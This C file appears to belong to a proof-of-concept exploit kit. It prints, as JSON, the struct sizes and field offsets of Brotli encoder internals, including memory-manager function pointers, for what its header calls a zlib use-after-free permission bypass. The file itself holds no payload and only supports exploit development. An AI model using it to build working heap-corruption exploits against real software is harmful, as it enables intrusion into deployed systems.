/*
 * calc-offsets.c — Print struct offsets for the zlib UAF permission bypass.
 *
 * Compile from the repository root:
 *   cc -I deps/brotli/c/include -I deps/brotli/c \
 *      -I deps/brotli/c/enc -I src \
 *      -include deps/brotli/c/include/brotli/types.h \
 *      -include deps/brotli/c/include/brotli/encode.h \
 *      pocs/calc-offsets.c -o pocs/calc-offsets
 *
 * Run:
 *   ./pocs/calc-offsets > pocs/offsets.json
 */

#include <stddef.h>
#include <stdint.h>
#include <stdio.h>

/* Brotli encoder includes — use include-path-relative names so this
   compiles both from the repo root (-I deps/brotli/c/...) and inside
   the Docker image (-I /brotli-headers/...). */
#include "state.h"
#include "compress_fragment.h"
#include "compress_fragment_two_pass.h"

int main(void) {
    printf("{\n");
    printf("  \"sizeof_BrotliEncoderState\": %zu,\n",
           sizeof(BrotliEncoderState));
    printf("  \"sizeof_MemoryManager\": %zu,\n", sizeof(MemoryManager));
    printf("  \"sizeof_RingBuffer\": %zu,\n", sizeof(RingBuffer));
    printf("  \"sizeof_BrotliEncoderParams\": %zu,\n",
           sizeof(BrotliEncoderParams));
    printf("  \"sizeof_Hasher\": %zu,\n", sizeof(Hasher));
    printf("  \"reserveSizeAndAlign\": %zu,\n",
           sizeof(size_t) > _Alignof(max_align_t) ? sizeof(size_t)
                                                   : _Alignof(max_align_t));
    printf("\n");

    /* BrotliEncoderState field offsets */
    printf("  \"off_params\": %zu,\n",
           offsetof(BrotliEncoderState, params));
    printf("  \"off_memory_manager\": %zu,\n",
           offsetof(BrotliEncoderState, memory_manager_));
    printf("  \"off_input_pos\": %zu,\n",
           offsetof(BrotliEncoderState, input_pos_));
    printf("  \"off_ringbuffer\": %zu,\n",
           offsetof(BrotliEncoderState, ringbuffer_));
    printf("  \"off_cmd_alloc_size\": %zu,\n",
           offsetof(BrotliEncoderState, cmd_alloc_size_));
    printf("  \"off_commands\": %zu,\n",
           offsetof(BrotliEncoderState, commands_));
    printf("  \"off_last_flush_pos\": %zu,\n",
           offsetof(BrotliEncoderState, last_flush_pos_));
    printf("  \"off_last_processed_pos\": %zu,\n",
           offsetof(BrotliEncoderState, last_processed_pos_));
    printf("  \"off_storage_size\": %zu,\n",
           offsetof(BrotliEncoderState, storage_size_));
    printf("  \"off_storage\": %zu,\n",
           offsetof(BrotliEncoderState, storage_));
    printf("  \"off_hasher\": %zu,\n",
           offsetof(BrotliEncoderState, hasher_));
    printf("  \"off_small_table\": %zu,\n",
           offsetof(BrotliEncoderState, small_table_));
    printf("  \"off_large_table\": %zu,\n",
           offsetof(BrotliEncoderState, large_table_));
    printf("  \"off_one_pass_arena\": %zu,\n",
           offsetof(BrotliEncoderState, one_pass_arena_));
    printf("  \"off_two_pass_arena\": %zu,\n",
           offsetof(BrotliEncoderState, two_pass_arena_));
    printf("  \"off_command_buf\": %zu,\n",
           offsetof(BrotliEncoderState, command_buf_));
    printf("  \"off_literal_buf\": %zu,\n",
           offsetof(BrotliEncoderState, literal_buf_));
    printf("  \"off_next_out\": %zu,\n",
           offsetof(BrotliEncoderState, next_out_));
    printf("  \"off_available_out\": %zu,\n",
           offsetof(BrotliEncoderState, available_out_));
    printf("  \"off_stream_state\": %zu,\n",
           offsetof(BrotliEncoderState, stream_state_));
    printf("  \"off_is_last_block_emitted\": %zu,\n",
           offsetof(BrotliEncoderState, is_last_block_emitted_));
    printf("  \"off_is_initialized\": %zu,\n",
           offsetof(BrotliEncoderState, is_initialized_));
    printf("\n");

    /* MemoryManager field offsets */
    printf("  \"mm_off_alloc_func\": %zu,\n",
           offsetof(MemoryManager, alloc_func));
    printf("  \"mm_off_free_func\": %zu,\n",
           offsetof(MemoryManager, free_func));
    printf("  \"mm_off_opaque\": %zu,\n",
           offsetof(MemoryManager, opaque));
    printf("\n");

    /* RingBuffer field offsets */
    printf("  \"rb_off_size\": %zu,\n", offsetof(RingBuffer, size_));
    printf("  \"rb_off_mask\": %zu,\n", offsetof(RingBuffer, mask_));
    printf("  \"rb_off_tail_size\": %zu,\n",
           offsetof(RingBuffer, tail_size_));
    printf("  \"rb_off_total_size\": %zu,\n",
           offsetof(RingBuffer, total_size_));
    printf("  \"rb_off_cur_size\": %zu,\n",
           offsetof(RingBuffer, cur_size_));
    printf("  \"rb_off_pos\": %zu,\n", offsetof(RingBuffer, pos_));
    printf("  \"rb_off_data\": %zu,\n", offsetof(RingBuffer, data_));
    printf("  \"rb_off_buffer\": %zu,\n", offsetof(RingBuffer, buffer_));
    printf("\n");

    /* BrotliEncoderParams field offsets (for quality, lgblock, lgwin) */
    printf("  \"params_off_quality\": %zu,\n",
           offsetof(BrotliEncoderParams, quality));
    printf("  \"params_off_lgwin\": %zu,\n",
           offsetof(BrotliEncoderParams, lgwin));
    printf("  \"params_off_lgblock\": %zu,\n",
           offsetof(BrotliEncoderParams, lgblock));
    printf("  \"params_off_dict_max_quality\": %zu,\n",
           offsetof(BrotliEncoderParams, dictionary.max_quality));
    printf("\n");

    /* Extra state field offsets needed for exploit */
    printf("  \"off_remaining_metadata_bytes\": %zu,\n",
           offsetof(BrotliEncoderState, remaining_metadata_bytes_));
    printf("  \"off_flint\": %zu,\n",
           offsetof(BrotliEncoderState, flint_));
    printf("\n");
    printf("  \"sizeof_BrotliOnePassArena\": %zu,\n",
           sizeof(BrotliOnePassArena));
    printf("  \"sizeof_BrotliTwoPassArena\": %zu\n",
           sizeof(BrotliTwoPassArena));

    printf("}\n");
    return 0;
}
